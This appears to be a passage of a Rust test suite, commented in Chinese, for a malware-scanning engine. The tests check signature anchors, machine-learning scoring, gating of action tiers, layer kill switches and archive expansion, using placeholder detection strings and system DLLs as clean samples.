    let err = e.scan(&[b'a'; 64], &ctx(&[], None)).unwrap_err();
    assert!(
        matches!(err, ScanError::TooLarge { .. }),
        "应为容量拒绝：{err}"
    );
}

#[test]
fn bad_threshold_config_fails_at_construction() {
    let cfg = EngineConfig {
        fuse: r6_engine::fuse::FusePolicy {
            record_min: 900,
            ..Default::default()
        },
        ..Default::default()
    };
    let err = match Engine::new(SigSet::new().finish(), cfg) {
        Ok(_) => panic!("阈值配反却被接受"),
        Err(e) => e,
    };
    assert!(matches!(err, ScanError::BadPolicy(_)), "{err}");
}

// ————————————————————————————— 随机输入的鲁棒性 —————————————————————————————

/// 随机字节 + 随机规则：不许 panic，且"没有精确级结论就不许进阻断档"必须成立。
#[test]
fn random_inputs_never_panic_and_never_block_without_definitive_source() {
    let mut state = 0x9E37_79B9_7F4A_7C15u64;
    let rnd = |state: &mut u64| -> u32 {
        *state = state
            .wrapping_mul(6364136223846793005)
            .wrapping_add(1442695040888963407);
        (*state >> 33) as u32
    };
    for round in 0..400 {
        let mut data: Vec<u8> = Vec::new();
        let len = (rnd(&mut state) as usize) % 2048;
        for _ in 0..len {
            let alphabet: [u8; 5] = [b'a', b'b', b'c', 0, 0xff];
            let b = match round % 4 {
                0 => (rnd(&mut state) & 0xff) as u8,
                1 => b"PK\x03\x04MZ\xe9"[rnd(&mut state) as usize % 5],
                2 => (rnd(&mut state) % 127) as u8,
                _ => alphabet[rnd(&mut state) as usize % alphabet.len()],
            };
            data.push(b);
        }
        if round % 3 == 0 {
            // 三分之一喂真 PE 头再随机截断，保证 PE 分支与畸形分支都被踩到
            let mut pe = clean_pe();
            let cut = (rnd(&mut state) as usize) % pe.len().max(1);
            pe.truncate(cut);
            data = pe;
        }
        let mut set = SigSet::new();
        let n = (rnd(&mut state) % 6) as usize;
        for i in 0..n {
            let plen = 1 + (rnd(&mut state) as usize) % 6;
            let pat: Vec<u8> = (0..plen).map(|_| (rnd(&mut state) & 0xff) as u8).collect();
            let _ = set.literals.insert(Literal {
                id: i as u32 + 1,
                pattern: pat,
                nocase: rnd(&mut state) % 2 == 0,
                name: TROJAN.into(),
                weight: (rnd(&mut state) % 1001) as u16,
                rule_version: 1,
            });
        }
        let e = match Engine::new(set.finish(), EngineConfig::default()) {
            Ok(e) => e,
            Err(_) => continue,
        };
        let r = match e.scan(&data, &ctx(&[], None)) {
            Ok(r) => r,
            Err(ScanError::TooLarge { .. }) => continue,
            Err(other) => panic!("随机输入触发了非预期错误：{other}"),
        };
        assert!(r.root.fused.score.value() <= 1000);
        if r.root.fused.definitive.is_empty() {
            assert!(
                r.root.fused.tier <= ActionTier::Prompt,
                "第 {round} 轮：无精确级结论却进了阻断档（score={}，证据={:?}）",
                r.root.fused.score.value(),
                r.detection
                    .evidence
                    .iter()
                    .map(|e| format!("{e:?}"))
                    .collect::<Vec<_>>()
            );
        }
        if r.root.fused.tier.must_be_reversible() {
            assert!(!r.detection.evidence.is_empty(), "阻断档缺证据");
        }
    }
}

// ————————————————————————————— S4 结构化锚点 —————————————————————————————

/// 真实样本：既提供字节，也提供"另一个实现怎么看它"。用系统文件是因为它一定有导入表，
/// 而且里面还有延迟导入 —— 键算错时那三条 delay 描述符会立刻让两侧对不上。
fn real_pe(name: &str) -> Option<(std::path::PathBuf, Vec<u8>)> {
    let root = std::env::var_os("SystemRoot")
        .or_else(|| std::env::var_os("WINDIR"))
        .map(std::path::PathBuf::from)
        .unwrap_or_else(|| std::path::PathBuf::from("C:\\Windows"));
    let path = root.join("System32").join(name);
    let bytes = std::fs::read(&path).ok()?;
    Some((path, bytes))
}

/// S4 规则里的键必须由**另一个独立实现**给。从 Rust 自己的输出抄一个十六进制进规则，
/// 这条门就退化成"我验我自己" —— 而泛化特征最坏的失效方式恰好是静默的：算子读错一个
/// 字段，键整体漂移，规则命不中，看起来像"这个家族我们没见过"。
fn oracle_impash(path: &std::path::Path) -> Option<(String, String)> {
    let tool = std::path::PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()?
        .parent()?
        .join("tools")
        .join("pe_oracle.py");
    if !tool.is_file() {
        eprintln!("跳过：找不到 oracle 脚本 {}", tool.display());
        return None;
    }
    let py = std::env::var("R6_PYTHON").unwrap_or_else(|_| "python".into());
    let out = Command::new(&py)
        .arg(&tool)
        .arg("--impash")
        .arg(path)
        .output()
        .ok()?;
    assert!(
        out.status.success(),
        "oracle 运行失败：{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let text = String::from_utf8_lossy(&out.stdout).into_owned();
    let line = text.lines().next().expect("oracle 输出了空内容，无法取键");
    let cols: Vec<&str> = line.split('\t').collect();
    assert_eq!(cols.len(), 3, "oracle 输出格式意外：{line:?}");
    Some((cols[1].to_string(), cols[2].to_string()))
}

fn engine_anchor(rule: &str, hashes: Vec<HashEntry>, cfg: EngineConfig) -> Engine {
    let mut set = SigSet::new();
    set.anchors = AnchorDb::parse_compact(rule).expect("测试里的 S4 规则必须合法");
    for h in hashes {
        set.hashes.insert(h);
    }
    Engine::new(set.finish(), cfg).expect("阈值配置必须自洽")
}

#[test]
fn s4_anchor_hit_from_external_digest_blocks_and_names_the_threat() {
    let Some((path, bytes)) = real_pe("kernel32.dll") else {
        eprintln!("跳过：没有真实 PE 语料");
        return;
    };
    let Some((_dlls, funcs)) = oracle_impash(&path) else {
        eprintln!("跳过：Python oracle 不可用");
        return;
    };
    assert!(!funcs.is_empty(), "oracle 认为 kernel32.dll 没有导入");

    let rule = format!("anchor\timpash.func\t{funcs}\t{TROJAN}\t900");
    let e = engine_anchor(&rule, vec![], EngineConfig::default());
    let r = e.scan(&bytes, &ctx(&[], None)).expect("扫描不应失败");

    assert!(
        r.root.fused.definitive.contains(&Layer::Signature),
        "S4 命中必须记成精确级"
    );
    match &r.detection.verdict {
        Verdict::Malicious { name, .. } => assert_eq!(name, TROJAN),
        other => panic!("S4 命中应是确定性判决，实得 {other:?}"),
    }
    assert_eq!(r.detection.tier, ActionTier::Block);
    // 本地轨只有一层给精确级结论 —— 按 §7.10 第 4 条够不到 V4（应急遏制要跨轨）。
    // 这条断言同时是"S4 不该被当成万能钥匙"的记账：泛化特征再稳也只是"一层说了话"。
    assert_ne!(r.detection.tier, ActionTier::Contain);

    let ev = r
        .detection
        .evidence
        .iter()
        .find(|e| matches!(e.kind, EvidenceKind::FeatureMatch { .. }))
        .expect("阻断档必须带人可读证据（§7.10）");
    match &ev.kind {
        EvidenceKind::FeatureMatch { feature, digest } => {
            assert_eq!(feature, "impash.func");
            assert_eq!(digest, &funcs, "证据里的键要能复现，否则复核无从下手");
        }
        other => unreachable!("其它证据类型不该出现在 S4 命中：{other:?}"),
    }
}

/// 打不中就是打不中：不能因为"这是系统文件、结构复杂"就顺手出个可疑结论。
/// 同一条规则换一份导入集合不同的真实镜像，必须完全没结论。
#[test]
fn s4_anchor_miss_produces_no_verdict() {
    let Some((kpath, _)) = real_pe("kernel32.dll") else {
        eprintln!("跳过：没有真实 PE 语料");
        return;
    };
    let Some((_, other_bytes)) = real_pe("win32u.dll") else {
        eprintln!("跳过：没有第二份真实 PE");
        return;
    };
    let Some((_dlls, funcs)) = oracle_impash(&kpath) else {
        eprintln!("跳过：Python oracle 不可用");
        return;
    };
    let rule = format!("anchor\timpash.func\t{funcs}\t{TROJAN}\t900");
    let e = engine_anchor(&rule, vec![], EngineConfig::default());
    let r = e.scan(&other_bytes, &ctx(&[], None)).expect("扫描不应失败");
    assert!(!r.detection.verdict.is_malicious());
    assert!(r.root.fused.definitive.is_empty());
}

/// I1 的另一半：每一层都可单独关停。特征码层被关掉时 S4 也不能说话。
#[test]
fn s4_anchor_is_killed_with_the_signature_layer() {
    let Some((path, bytes)) = real_pe("kernel32.dll") else {
        eprintln!("跳过：没有真实 PE 语料");
        return;
    };
    let Some((_dlls, funcs)) = oracle_impash(&path) else {
        eprintln!("跳过：Python oracle 不可用");
        return;
    };
    let rule = format!("anchor\timpash.func\t{funcs}\t{TROJAN}\t900");
    let cfg = EngineConfig {
        enabled: LayerMask::all().turned(Layer::Signature, false),
        ..EngineConfig::default()
    };
    let e = engine_anchor(&rule, vec![], cfg);
    let r = e.scan(&bytes, &ctx(&[], None)).expect("扫描不应失败");
    assert!(
        !r.detection.verdict.is_malicious(),
        "关停特征码层后 S4 仍在判决"
    );
    assert!(r.root.fused.definitive.is_empty());
}

/// S1 的"已知良性"能翻掉概率级结论，翻不掉精确级：合法签名/良性哈希撞上 S4 命中，
/// 正是"合法样本被拿去承载载荷"的形态，必须留在阻断档并送复核（§8.1）。
#[test]
fn s4_definitive_hit_is_not_exculpated_by_a_benign_hash() {
    let Some((path, bytes)) = real_pe("kernel32.dll") else {
        eprintln!("跳过：没有真实 PE 语料");
        return;
    };
    let Some((_dlls, funcs)) = oracle_impash(&path) else {
        eprintln!("跳过：Python oracle 不可用");
        return;
    };
    let rule = format!("anchor\timpash.func\t{funcs}\t{TROJAN}\t900");
    let benign = HashEntry {
        sha256: sha256(&bytes),
        verdict: HashVerdict::Benign,
        name: "Trusted:Win32/TestBenign".into(),
        weight: 0,
    };
    let e = engine_anchor(&rule, vec![benign], EngineConfig::default());
    let r = e.scan(&bytes, &ctx(&[], None)).expect("扫描不应失败");
    assert!(
        r.detection.verdict.is_malicious(),
        "良性哈希把 S4 精确命中翻掉了：{:?}",
        r.detection.verdict
    );
    assert_eq!(r.detection.tier, ActionTier::Block);
    assert!(
        r.detection.needs_review,
        "两条精确级结论互相矛盾必须进复核队列"
    );
}

// ————————————————————————————— L3 模型层 —————————————————————————————

/// 演示评分卡：`aslr` 满值贡献 900‰。
/// **它是演示权重，不是产品模型** —— 真正的权重需要带标注样本（§19-Q8），
/// 这里要验的是判决纪律，不是检出率。
fn demo_model() -> r6_ml::Model {
    let text = "model\tDemo:M-PE\t1\t1\t-50\nterm\taslr\t900";
    r6_ml::Model::parse_compact(text).expect("演示模型必须合法")
}

fn engine_with_model(model: bool, cfg: EngineConfig) -> Engine {
    let mut c = cfg;
    c.model = if model { Some(demo_model()) } else { None };
    Engine::new(SigSet::new().finish(), c).expect("阈值配置必须自洽")
}

/// §7.10.1 第 1 条的 ML 侧：**模型单独永远进不了阻断档**。
/// 分数 850‰ 已经远超 block_min(500)，但它是概率级结论，所以只能到 V2 并等用户决定。
/// 这条是整个 L3 的安全边界：可解释性不足的东西不配有处置权。
#[test]
fn model_alone_cannot_reach_the_block_tier() {
    let e = engine_with_model(true, EngineConfig::default());
    let bytes = clean_pe();
    let r = e.scan(&bytes, &ctx(&[], None)).expect("扫描不应失败");
    assert!(
        r.root.fused.indicative.contains(&Layer::MachineLearning),
        "模型结论必须记在概率级一侧：{:?}",
        r.root.fused.indicative
    );
    assert!(r.root.fused.definitive.is_empty());
    assert!(
        r.detection.tier <= ActionTier::Prompt,
        "单靠模型进了 {:?}",
        r.detection.tier
    );
    assert!(!r.detection.verdict.is_malicious(), "ML 单独不得命名威胁");
    assert!(r.detection.score.value() >= 500, "模型分数应参与合计");
    // 黑箱判决不进证据链：证据必须是 Top-K 特征贡献
    let ev = r
        .detection
        .evidence
        .iter()
        .find(|e| matches!(e.kind, EvidenceKind::ModelFeatures { .. }))
        .expect("ML 结论必须带 ModelFeatures 证据");
    match &ev.kind {
        EvidenceKind::ModelFeatures {
            model,
            top_features,
        } => {
            assert_eq!(model, "Demo:M-PE@v1");
            assert_eq!(top_features.len(), 1, "演示模型只有一个非零项");
            assert_eq!(top_features[0].0, "aslr");
            assert_eq!(top_features[0].1, 900);
        }
        other => unreachable!("不该出现的证据：{other:?}"),
    }
    // 同一输入两次判决必须逐位相同（整数推理的意义所在）
    let r2 = e.scan(&bytes, &ctx(&[], None)).expect("第二次扫描");
    assert_eq!(r.detection, r2.detection);
}

/// 模型 + 精确级结论（这里用 S2 强字面串）→ 进阻断档。
/// 这条测试防止把"ML 不得单独阻断"实现成"ML 完全不参与阻断"。
#[test]
fn model_plus_definitive_reaches_block() {
    let lit = Literal {
        id: 1,
        pattern: b"DEMO-BEACON".to_vec(),
        nocase: false,
        name: RANSOM.into(),
        weight: 600,
        rule_version: 1,
    };
    let mut set = SigSet::new();
    set.literals.insert(lit).unwrap();
    let cfg = EngineConfig {
        model: Some(demo_model()),
        ..EngineConfig::default()
    };
    let e = Engine::new(set.finish(), cfg).expect("配置必须自洽");

    let mut bytes = clean_pe();
    bytes.extend_from_slice(b"xx DEMO-BEACON yy");
    let r = e.scan(&bytes, &ctx(&[], None)).expect("扫描不应失败");
    assert!(r.root.fused.definitive.contains(&Layer::Signature));
    assert!(r.root.fused.indicative.contains(&Layer::MachineLearning));
    assert_eq!(r.detection.tier, ActionTier::Block);
    assert!(r.detection.verdict.is_malicious());
    // 两档证据都要在：精确级给命名，ML 给可解释性
    assert!(r
        .detection
        .evidence
        .iter()
        .any(|e| matches!(e.kind, EvidenceKind::Literal { .. })));
    assert!(r
        .detection
        .evidence
        .iter()
        .any(|e| matches!(e.kind, EvidenceKind::ModelFeatures { .. })));
}

/// I1 的层可单独关停：关掉 L3 之后模型必须完全不出声，并把"没做什么"记进 notes。
#[test]
fn model_layer_is_killable_and_records_that() {
    let cfg = EngineConfig {
        enabled: LayerMask::all().turned(Layer::MachineLearning, false),
        ..EngineConfig::default()
    };
    let e = engine_with_model(true, cfg);
    let r = e.scan(&clean_pe(), &ctx(&[], None)).expect("扫描不应失败");
    assert!(
        !r.root.fused.indicative.contains(&Layer::MachineLearning),
        "关停 L3 后模型仍在说话"
    );
    // 关停后的分数必须与"根本没有模型"时完全相同 —— 不是"少一点"，而是一样
    let plain = engine_with_model(
        false,
        EngineConfig {
            enabled: LayerMask::all().turned(Layer::MachineLearning, false),
            ..EngineConfig::default()
        },
    );
    let base = plain
        .scan(&clean_pe(), &ctx(&[], None))
        .expect("无模型扫描")
        .root
        .fused
        .score
        .value();
    assert_eq!(
        r.root.fused.score.value(),
        base,
        "关停 L3 的残余分数与无模型时不一致"
    );
    assert!(
        r.root.notes.iter().any(|n| n.contains("L3 模型层已被关停")),
        "关掉了却没记账：{:?}",
        r.root.notes
    );
}

/// 没有模型是**正常状态**而不是故障：本地轨必须完整可用（§8.2 的自足定义）。
#[test]
fn absent_model_is_not_an_error() {
    let e = engine_with_model(false, EngineConfig::default());
    let r = e
        .scan(&clean_pe(), &ctx(&[], None))
        .expect("无模型也必须能扫");
    assert!(!r.detection.verdict.is_malicious());
    assert!(!r
        .detection
        .evidence
        .iter()
        .any(|e| matches!(e.kind, EvidenceKind::ModelFeatures { .. })));
    // 非 PE 对象不抽特征：没有结构事实就没有分数
    let txt = b"just a text file, not a PE".to_vec();
    let r2 = e.scan(&txt, &ctx(&[], None)).expect("纯文本不应失败");
    assert!(!r2
        .detection
        .evidence
        .iter()
        .any(|e| matches!(e.kind, EvidenceKind::ModelFeatures { .. })));
}

// ——————————————————————————— L3 的 GBDT 臂（M5-3） ———————————————————————————
//
// 上面那一组验的是**线性评分卡**的判决纪律；这一组验的是引擎真正会下发的那条臂：
// 316 维 r6-vec3 + 树模型 + 校准表。测试里用的是 1 棵树的玩具模型，但**布局与维数是真的**
// （`r6-vec3`、316 维），所以装载期的三重校验、特征命名、归因与校准映射走的都是产线代码；
// 真模型（400 棵）的产物验收在 `crates/r6-ml/tests/gbdt_export.rs`。

/// 玩具 GBDT：单树，分裂在第 `column` 维、阈值 -1（任何非负值都走右叶子 +5000）。
/// 于是"哪个特征拿到归因"完全由 `column` 决定 —— 可控/不可变那两条测试就靠这一点对照。
/// 用的两个列号是 **58（`hist[0]`，内容列）与 9（`coff.timestamp`，可控列）**；
/// 第 0 维（`general.size`）在 §8.1zj 之后已归入可控列，不能再当"不可变依据"的例子。
fn tiny_trees(column: usize) -> r6_ml::gbdt::CalibratedTrees {
    let text = format!(
        "ensemble\ttiny-model\t7\tr6-vec3\t316\t1\tsigmoid\n\
tree\t0\t1000\n\
node\t0\t{column}\t-1000\t-1\t-2\n\
leaf\t0\t0\t-9000\n\
leaf\t0\t1\t5000\n"
    );
    r6_ml::gbdt::CalibratedTrees::parse(&text, TINY_CAL).expect("玩具 GBDT 必须能装载")
}

const TINY_CAL: &str =
    "calibration\ttiny-cal\t3\tr6-vec3\nanchor\t50\t100\nanchor\t200\t400\ncap\t400\n";

fn engine_with_trees(trees: Option<r6_ml::gbdt::CalibratedTrees>, cfg: EngineConfig) -> Engine {
    let mut c = cfg;
    c.trees = trees;
    Engine::new(SigSet::new().finish(), c).expect("阈值配置必须自洽")
}

fn gbdt_evidence(r: &r6_engine::ScanResult) -> (String, Vec<(String, i32)>) {
    let ev = r
        .detection
        .evidence
        .iter()
        .find(|e| matches!(e.kind, EvidenceKind::ModelFeatures { .. }))
        .expect("GBDT 结论必须带 ModelFeatures 证据");
    match &ev.kind {
        EvidenceKind::ModelFeatures {
            model,
            top_features,
        } => (model.clone(), top_features.clone()),
        other => unreachable!("不该出现的证据：{other:?}"),
    }
}

fn notes_of(r: &r6_engine::ScanResult) -> String {
    r.detection
        .evidence
        .iter()
        .flat_map(|e| e.note.clone())
        .collect::<Vec<_>>()
        .join("\n")
}

/// GBDT 单独：**满置信（993‰）时按新政策可以阻断**，但证据必须写的是**列名**
/// （不是下标、不是空）——"能阻断"和"说得出凭什么"必须同时成立。
///
/// 2026-11-17 政策变更：旧断言是 `tier <= Prompt`，守"模型永无处置权"。
/// 用户授权后改为"高置信 + 不可变依据 ⇒ 可阻断"，`gbdt_alone_with_rollback_disabled`
/// 那条测试证明把 `model_conf_block_min` 设 0 就回到旧行为。
#[test]
fn gbdt_high_confidence_blocks_and_names_its_columns() {
    let e = engine_with_trees(Some(tiny_trees(58)), EngineConfig::default());
    let bytes = clean_pe();
    let r = e.scan(&bytes, &ctx(&[], None)).expect("扫描不应失败");
    assert!(r.root.fused.indicative.contains(&Layer::MachineLearning));
    assert!(r.root.fused.definitive.is_empty(), "模型不得自己变精确级");
    // 993‰ ≥ model_conf_block_min(800) 且第 0 维是内容列（不可变）⇒ 新政策下可阻断。
    assert_eq!(
        r.detection.tier,
        ActionTier::Block,
        "高置信 + 不可变依据应当阻断（新政策）：{:?}",
        r.detection.tier
    );
    // 概率 993‰ ≥ 第二锚点(200‰) ⇒ 贡献 400‰，而 cap 永远够不到 block_min(500)
    assert!(
        r.detection.score.value() >= 400,
        "校准贡献没进合计：{}",
        r.detection.score.value()
    );
    let (label, top) = gbdt_evidence(&r);
    assert_eq!(
        label, "tiny-model@v7+tiny-cal@v3",
        "label 必须把校准表也写上"
    );
    assert!(!top.is_empty(), "证据里没有 Top-K —— 那就是黑箱判决");
    assert_eq!(top[0].0, "hist[0]", "归因该落在那一维上：{top:?}");
    let names = r6_ml::layouts::vec3_names();
    for (n, _) in &top {
        assert!(names.contains(&n.as_str()), "证据里的 {n:?} 不在布局中");
    }
    // 说明里要能读出"概率→贡献"的映射，否则复核的人对不上账
    assert!(notes_of(&r).contains("校准贡献"), "{}", notes_of(&r));
    // 确定性：同一输入两次判决逐位相同
    let r2 = e.scan(&bytes, &ctx(&[], None)).expect("第二次扫描");
    assert_eq!(r.detection, r2.detection);
}

/// **回滚测试**：把 `model_conf_block_min` 设 0，高置信模型必须回到"只到询问档"的旧行为。
///
/// 这条是政策变更的"可回滚"证明 —— 架构改动允许，但必须能被一个配置值关掉，
/// 而不是只能在源码里 revert。没有这条，改判据就没有退路。
#[test]
fn gbdt_high_confidence_falls_back_to_prompt_when_path_disabled() {
    let mut cfg = EngineConfig::default();
    cfg.fuse.model_conf_block_min = 0;
    let policy = cfg.fuse;
    assert!(policy.check().is_ok(), "0 是合法的关闭值");
    let e = engine_with_trees(Some(tiny_trees(58)), cfg);
    let r = e.scan(&clean_pe(), &ctx(&[], None)).expect("扫描不应失败");
    assert!(
        r.detection.tier <= ActionTier::Prompt,
        "关掉高置信路径后仍在阻断档：{:?}",
        r.detection.tier
    );
    assert!(
        !r.detection.verdict.is_malicious(),
        "关掉后不该是 malicious"
    );
}

/// **只有可控列撑着的那份读数**必须被压到 `MUTABLE_ONLY_CAP` 之下（M2-13 在 ML 层的写法）。
///
/// 对照的构造方式很要紧：两个引擎、同一个文件、同一个叶子形状，**只有分裂列不同**
/// （第 9 维 `coff.timestamp` 是可控列，第 0 维 `general.size` 是内容列）。
/// 于是分差只能来自那条纪律，不可能来自别处的巧合。
#[test]
fn a_reading_resting_only_on_mutable_columns_is_capped() {
    let bytes = clean_pe();
    let c = ctx(&[], None);
    let base = engine_with_trees(None, EngineConfig::default())
        .scan(&bytes, &c)
        .expect("无模型扫描")
        .detection
        .score
        .value();
    let immutable = engine_with_trees(Some(tiny_trees(58)), EngineConfig::default())
        .scan(&bytes, &c)
        .expect("内容列分裂");
    let mutable = engine_with_trees(Some(tiny_trees(9)), EngineConfig::default())
        .scan(&bytes, &c)
        .expect("可控列分裂");

    assert_eq!(
        immutable.detection.score.value() - base,
        400,
        "内容列的那份读数该拿到完整的校准贡献（base={base}）"
    );
    assert!(
        mutable.detection.score.value() - base <= r6_types::MUTABLE_ONLY_CAP,
        "只有可控列在推，却拿到 {} 分（base={base}）",
        mutable.detection.score.value() - base
    );
    // **2026-11-17 政策变更**：内容列（不可变）模型满置信（993‰）现在**可以**阻断 ——
    // 这是用户明确授权的架构变更（`FusePolicy::model_conf_block_min`），目的是把
    // "模型满置信但结构证据弱"的样本从询问档提到阻断档。
    // 旧的 `== Prompt` 断言守的是"模型永无处置权"，那条政策已被替换；下面这条
    // 断言新契约：不可变 + 高置信 ⇒ 阻断。
    assert_eq!(
        immutable.detection.tier,
        ActionTier::Block,
        "不可变列的高置信模型结论应当可以阻断（新政策）"
    );
    // 纯可控列那条防线**原样保留**：这正是这次变更不能碰的东西。
    assert!(
        mutable.detection.tier <= ActionTier::Record,
        "纯可控的读数还在打扰用户：{:?}",
        mutable.detection.tier
    );
    // 说明里必须写出"为什么这份贡献被降级"，否则一线看到的是"分数莫名其妙地低"
    assert!(
        notes_of(&mutable).contains("正向依据全部来自可控列"),
        "降级了却没说：{}",
        notes_of(&mutable)
    );
}

/// I1 的独立关停，**两个方向都要验**：关掉 L2 不该连带关掉 L3（这条以前是错的：
/// L3 嵌在 L2 分支里，`--disable L2` 会顺手把模型也关掉，而输出上看不出差别）；
/// 关掉 L3 则必须完全不出声并记账。
#[test]
fn ml_survives_the_signature_layer_and_dies_on_its_own_switch() {
    let bytes = clean_pe();
    let c = ctx(&[], None);

    let r = engine_with_trees(
        Some(tiny_trees(58)),
        EngineConfig {
            enabled: LayerMask::all().turned(Layer::Signature, false),
            ..EngineConfig::default()
        },
    )
    .scan(&bytes, &c)
    .expect("扫描不应失败");
    assert!(
        r.root
            .notes
            .iter()
            .any(|n| n.contains("L2 特征码层已被关停")),
        "{:?}",
        r.root.notes
    );
    assert!(
        r.root.fused.indicative.contains(&Layer::MachineLearning),
        "关掉 L2 之后 L3 也不出声了 —— 独立关停被实现成了连带关停"
    );

    let r2 = engine_with_trees(
        Some(tiny_trees(58)),
        EngineConfig {
            enabled: LayerMask::all().turned(Layer::MachineLearning, false),
            ..EngineConfig::default()
        },
    )
    .scan(&bytes, &c)
    .expect("扫描不应失败");
    assert!(
        !r2.root.fused.indicative.contains(&Layer::MachineLearning),
        "关掉 L3 之后模型仍在说话"
    );
    assert!(
        r2.root
            .notes
            .iter()
            .any(|n| n.contains("L3 模型层已被关停")),
        "关掉了却没记账：{:?}",
        r2.root.notes
    );
    // 关停后的分数必须与"根本没有模型"时一样，不是"少一点"
    let plain = engine_with_trees(
        None,
        EngineConfig {
            enabled: LayerMask::all().turned(Layer::MachineLearning, false),
            ..EngineConfig::default()
        },
    );
    assert_eq!(
        r2.detection.score.value(),
        plain
            .scan(&bytes, &c)
            .expect("无模型")
            .detection
            .score
            .value()
    );
}

/// 两条模型臂并存时**同层取最大**，不是相加：否则"多装一个模型"就成了刷分开关。
#[test]
fn two_model_arms_do_not_stack() {
    let bytes = clean_pe();
    let c = ctx(&[], None);
    let only_linear = engine_with_model(true, EngineConfig::default())
        .scan(&bytes, &c)
        .expect("线性臂")
        .detection
        .score
        .value();
    let both = Engine::new(
        SigSet::new().finish(),
        EngineConfig {
            model: Some(demo_model()),
            trees: Some(tiny_trees(58)),
            ..EngineConfig::default()
        },
    )
    .expect("配置必须自洽")
    .scan(&bytes, &c)
    .expect("两臂并存");
    assert_eq!(
        both.detection.score.value(),
        only_linear,
        "两条臂叠加了（线性 900‰、GBDT 400‰，同层取最大应是 900‰）"
    );
}

/// 非 PE 对象不抽特征 —— 而且必须**说出来**："这一层没评"与"评了没发现问题"
/// 在输出上长得一样，是把"没检出"读成"干净"的经典入口。
#[test]
fn non_pe_objects_are_not_scored_and_say_so() {
    let e = engine_with_trees(Some(tiny_trees(58)), EngineConfig::default());
    let txt = b"just a text file, not a PE".to_vec();
    let r = e.scan(&txt, &ctx(&[], None)).expect("纯文本不应失败");
    assert!(!r
        .detection
        .evidence
        .iter()
        .any(|e| matches!(e.kind, EvidenceKind::ModelFeatures { .. })));
    assert!(
        r.root.notes.iter().any(|n| n.contains("L3 未评分")),
        "没评分却没记账：{:?}",
        r.root.notes
    );
}

/// 低于最低锚点 = 模型什么都不说 = 不出贡献，但要记账（否则"被校准表压到 0"
/// 与"模型没跑"在输出上一样）。
#[test]
fn a_reading_below_the_lowest_anchor_contributes_nothing_but_is_recorded() {
    // 分裂在第 0 维、阈值取 i64::MAX ⇒ 任何真文件都走左叶子（-9000）→ sigmoid(-9) ≈ 0‰
    let text = format!(
        "ensemble\tquiet\t1\tr6-vec3\t316\t1\tsigmoid\n\
tree\t0\t1000\n\
node\t0\t0\t{}\t-1\t-2\n\
leaf\t0\t0\t-9000\n\
leaf\t0\t1\t5000\n",
        i64::MAX
    );
    let trees = r6_ml::gbdt::CalibratedTrees::parse(&text, TINY_CAL).expect("装载");
    let e = engine_with_trees(Some(trees), EngineConfig::default());
    let r = e.scan(&clean_pe(), &ctx(&[], None)).expect("扫描不应失败");
    assert!(!r
        .detection
        .evidence
        .iter()
        .any(|e| matches!(e.kind, EvidenceKind::ModelFeatures { .. })));
    assert!(
        r.root.notes.iter().any(|n| n.contains("低于最低锚点")),
        "{:?}",
        r.root.notes
    );
}

/// GBDT + 精确级结论 → 进阻断档。防止把"模型不得单独阻断"实现成"模型完全不参与阻断"。
#[test]
fn gbdt_plus_definitive_reaches_block() {
    let lit = Literal {
        id: 1,
        pattern: b"DEMO-BEACON".to_vec(),
        nocase: false,
        name: RANSOM.into(),
        weight: 600,
        rule_version: 1,
    };
    let mut set = SigSet::new();
    set.literals.insert(lit).unwrap();
    let e = Engine::new(
        set.finish(),
        EngineConfig {
            trees: Some(tiny_trees(58)),
            ..EngineConfig::default()
        },
    )
    .expect("配置必须自洽");
    let mut bytes = clean_pe();
    bytes.extend_from_slice(b"xx DEMO-BEACON yy");
    let r = e.scan(&bytes, &ctx(&[], None)).expect("扫描不应失败");
    assert!(r.root.fused.definitive.contains(&Layer::Signature));
    assert!(r.root.fused.indicative.contains(&Layer::MachineLearning));
    assert_eq!(r.detection.tier, ActionTier::Block);
    assert!(r.detection.verdict.is_malicious());
    // 两档证据都要在：精确级给命名，模型给可解释性
    assert!(r
        .detection
        .evidence
        .iter()
        .any(|e| matches!(e.kind, EvidenceKind::Literal { .. })));
    assert!(r
        .detection
        .evidence
        .iter()
        .any(|e| matches!(e.kind, EvidenceKind::ModelFeatures { .. })));
}

/// 数据描述符 zip（本地头 bit 3）：尺寸/CRC 只在数据描述符与中央目录里。
/// 夹具由 `tools/make_zip_dd_fixture.py` 生成（CPython 写到不可 seek 的流 + Windows tar 回读校验）。
/// 修复前：成员一个都打不开（"压缩长度不符"），现在：两个成员都进判决面，规则照常命中。
#[test]
fn a_data_descriptor_zip_is_expanded_and_its_members_are_scanned() {
    const DD: &[u8] = include_bytes!("fixtures/dd.zip");
    let e = engine(
        vec![literal(1, b"second member", TROJAN, 600)],
        vec![],
        AllowList::default(),
    );
    let r = e.scan(DD, &ctx(&[], None)).expect("扫描不应失败");
    let labels: Vec<&str> = r.members.iter().map(|m| m.label.as_str()).collect();
    assert_eq!(labels, vec!["a.txt", "b.txt"], "{labels:?}");
    assert_eq!(
        r.members.iter().find(|m| m.label == "a.txt").unwrap().size,
        1150,
        "尺寸必须来自中央目录"
    );
    assert_eq!(
        r.detection.tier,
        ActionTier::Block,
        "成员里的规则必须能定案：{:?}",
        r.detection.verdict
    );
}

/// LZX 压缩的 CAB（makecab 产物，期望值由 tar/expand 校验）：成员必须被解出来并进入判决面。
#[test]
fn an_lzx_cab_is_expanded_and_scanned() {
    const LZX: &[u8] = include_bytes!("../../r6-lzx/tests/fixtures/lzx_text.cab");
    let e = engine(
        vec![literal(1, b"Document_Open", TROJAN, 600)],
        vec![],
        AllowList::default(),
    );
    let r = e.scan(LZX, &ctx(&[], None)).expect("扫描不应失败");
    let labels: Vec<&str> = r.members.iter().map(|m| m.label.as_str()).collect();
    assert!(
        labels.contains(&"lzx_text.bin"),
        "LZX 成员没被解出来：{labels:?} 记账={:?}",
        r.root.notes
    );
    assert_eq!(
        r.detection.tier,
        ActionTier::Block,
        "成员里的规则必须能定案：{:?}",
        r.detection.verdict
    );
}

// ————————————————————————— §4.6 第三关之外：确证主张端到端（M9-1 ⑤）—————————————————————————
//
// 这两条测试补的是 §8.1zb 自己点名的那个洞：三关机制有 16 条单元测试、有融合层的对照测试，
// 但**没有一个扫描结果真的走到过 `ModelDefinitive`** —— 也就是"能走但没人走"。
// 没走过的路径等于没测过：`scan.rs` 里那段构造 claim 的代码写错了（比如把 cap 后的贡献
// 当概率送进第二关），今天这些测试一条都不会红。

/// 三棵树、各自分裂在**内容列**（`hist[0]`/`hist[1]`/`hist[2]`）上。
